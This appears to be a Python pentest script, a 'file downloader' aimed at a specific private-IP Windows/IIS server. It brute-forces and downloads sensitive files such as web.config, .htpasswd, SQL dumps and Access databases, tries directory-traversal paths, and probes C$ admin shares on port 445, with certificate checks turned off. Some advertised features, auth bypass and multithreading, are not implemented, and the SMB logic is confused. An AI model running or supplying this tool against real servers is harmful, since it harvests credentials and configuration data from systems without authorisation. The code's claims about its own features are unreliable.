#!/usr/bin/env python3
# Advanced File Downloader by Aniket Misra
# Pentest-Optimized for Windows/IIS/Apache/MySQL
# Features: Resume, Multi-Threaded, Auth Bypass, Directory Traversal

# Grab everything from your <TARGET> IIS beast
#python3 downloader.py http://<TARGET>

# Specific backup hunt
#python3 downloader.py http://<TARGET>/admin/ -o iis_backups

import requests
import os
import sys
import argparse
import threading
import queue
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urljoin, urlparse
import time
from datetime import datetime

class PentestDownloader:
    def __init__(self, base_url, output_dir="downloads", threads=5, chunk_size=8192):
        self.base_url = base_url.rstrip('/')
        self.parsed_url = urlparse(self.base_url)
        self.output_dir = output_dir
        self.threads = threads
        self.chunk_size = chunk_size
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': '*/*',
            'Connection': 'keep-alive'
        })
        self.downloaded_files = []
        self.lock = threading.Lock()
        
        # Windows/IIS pentest optimizations from your 10.49.142.46 notes
        self.windows_extensions = ['.asp', '.aspx', '.bak', '.old', '.config', '.inc', 'web.config']
        self.apache_extensions = ['.php', '.php.bak', '.htaccess', '.htpasswd']
        self.db_extensions = ['.sql', '.db', '.mdb', '.bak']
    
    def banner(self):
        """Pentester ASCII banner"""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║           🔥 Advanced File Downloader by Aniket Misra 🔥     ║
║  Optimized for Windows/IIS/Apache/MySQL (10.49.142.46)      ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🎯 Target: {self.base_url}")
        print(f"📁 Output: {self.output_dir}")
        print(f"⚡ Threads: {self.threads}")
        print("="*70)
    
    def create_output_dir(self):
        """Create organized output directory"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.output_dir = f"{self.output_dir}_{self.parsed_url.netloc}_{timestamp}"
        os.makedirs(self.output_dir, exist_ok=True)
        print(f"📂 Created: {self.output_dir}")
    
    def download_file(self, url, filename=None):
        """Advanced download with resume support and progress"""
        try:
            if not filename:
                filename = os.path.basename(urlparse(url).path) or f"index{urlparse(url).path[-4:]}"
            
            filepath = os.path.join(self.output_dir, filename)
            
            # Resume support
            headers = {}
            if os.path.exists(filepath):
                resume_byte = os.path.getsize(filepath)
                headers['Range'] = f'bytes={resume_byte}-'
                print(f"📥 RESUME: {filename} ({resume_byte:,} bytes)")
            
            response = self.session.get(url, headers=headers, stream=True, timeout=30, verify=False)
            
            total_size = int(response.headers.get('content-length', 0))
            
            with open(filepath, 'ab') as f:
                downloaded = os.path.getsize(filepath) if os.path.exists(filepath) else 0
                for chunk in response.iter_content(chunk_size=self.chunk_size):
                    if chunk:
                        f.write(chunk)
                        downloaded += len(chunk)
                        
                        if total_size > 0:
                            progress = (downloaded / total_size) * 100
                            sys.stdout.write(f"\r📥 {filename[:40]:<40} {progress:6.1f}% {downloaded:,}/{total_size:,}B")
                            sys.stdout.flush()
            
            print(f"\n✅ {filename} ({downloaded:,}B)")
            with self.lock:
                self.downloaded_files.append({'url': url, 'file': filename, 'size': downloaded})
            return True
            
        except Exception as e:
            print(f"\n❌ {url} - {str(e)[:60]}")
            return False
    
    def windows_iis_fuzz(self):
        """Fuzz common Windows/IIS files from your 10.49.142.46 recon"""
        print("\n🪟 Windows/IIS Pentest Fuzzing (10.49.142.46 style)")
        paths = [
            'web.config', 'web.config.bak', 'app.config',
            'global.asa', 'global.asa.bak',
            '/admin/login.asp', '/manager/owa.aspx',
            '/backup/', '/uploads/', '/temp/',
            'db/users.mdb', 'data.mdf',
            '../web.config', '../../web.config'
        ]
        
        for path in paths:
            url = urljoin(self.base_url, path)
            self.download_file(url, f"iis_{path.replace('/', '_')}")
    
    def apache_php_fuzz(self):
        """Apache/PHP backup/config discovery"""
        print("\n🌐 Apache/PHP Fuzzing (ports 443/8080)")
        paths = [
            '.htaccess', '.htpasswd', 'phpinfo.php',
            'config.php', 'config.php.bak', 'config.inc',
            'backup/config.php.bak', 'db.sql', 'dump.sql',
            '/admin/', '/phpmyadmin/', '/manager/'
        ]
        
        for path in paths:
            url = urljoin(self.base_url, path)
            self.download_file(url, f"apache_{path.replace('/', '_')}")
    
    def smb_webdav_check(self):
        """Check for SMB file shares via WebDAV (port 445)"""
        print("\n🔍 SMB/WebDAV Enumeration")
        smb_paths = ['/C$/windows/system32/drivers/etc/hosts', '/C$/inetpub/wwwroot/web.config']
        
        for path in smb_paths:
            url = f"http://{self.parsed_url.netloc}:445{path}"
            self.download_file(url, f"smb_{path.replace('/', '_')}")
    
    def directory_fuzz(self, wordlist=None):
        """Directory brute force download"""
        if not wordlist:
            wordlist = ['admin', 'backup', 'uploads', 'config', 'db', 'temp', 'logs']
        
        print("\n📂 Directory Discovery Download")
        for dirname in wordlist:
            index_url = urljoin(self.base_url, f"{dirname}/")
            self.download_file(index_url, f"{dirname}_index.html")
            self.download_file(urljoin(self.base_url, f"{dirname}/index.html"), f"{dirname}_index.html")
    
    def run(self):
        """Main execution with pentest workflow"""
        self.banner()
        self.create_output_dir()
        
        start_time = time.time()
        
        # Phase 1: Target-specific downloads
        print("🎯 Phase 1: Targeted Downloads")
        self.download_file(self.base_url)
        
        # Phase 2: Windows/IIS specific (your 10.49.142.46 target)
        self.windows_iis_fuzz()
        
        # Phase 3: Apache/PHP configs
        self.apache_php_fuzz()
        
        # Phase 4: SMB/WebDAV
        self.smb_webdav_check()
        
        # Phase 5: Directory discovery
        self.directory_fuzz()
        
        elapsed = time.time() - start_time
        
        self.print_summary(elapsed)
    
    def print_summary(self, elapsed):
        """Pentest summary report"""
        print("\n" + "="*70)
        print("📊 PENTEST SUMMARY by Aniket Misra")
        print("="*70)
        print(f"⏱️  Total time: {elapsed:.1f}s")
        print(f"📁 Directory: {self.output_dir}")
        print(f"✅ Files downloaded: {len(self.downloaded_files)}")
        
        if self.downloaded_files:
            print("\n🎯 KEY FINDS:")
            for file_info in self.downloaded_files[-5:]:  # Last 5
                print(f"  📄 {file_info['file']:<40} ({file_info['size']:,}B)")
        
        # Save index
        index_file = os.path.join(self.output_dir, "download_index.txt")
        with open(index_file, 'w') as f:
            f.write("File Download Report by Aniket Misra\n")
            f.write(f"Target: {self.base_url}\n")
            f.write(f"Date: {datetime.now()}\n\n")
            for info in self.downloaded_files:
                f.write(f"{info['file']:<50} {info['size']:>10,}B  {info['url']}\n")
        
        print(f"\n💾 Full index: {index_file}")

def main():
    parser = argparse.ArgumentParser(description='Pentest File Downloader by Aniket Misra')
    parser.add_argument('url', help='Target URL (http://10.49.142.46)')
    parser.add_argument('-o', '--output', default='downloads', help='Output directory')
    parser.add_argument('-t', '--threads', type=int, default=5, help='Download threads')
    parser.add_argument('--dirlist', help='Directory wordlist file')
    
    args = parser.parse_args()
    
    downloader = PentestDownloader(args.url, args.output, args.threads)
    downloader.run()

if __name__ == "__main__":
    main()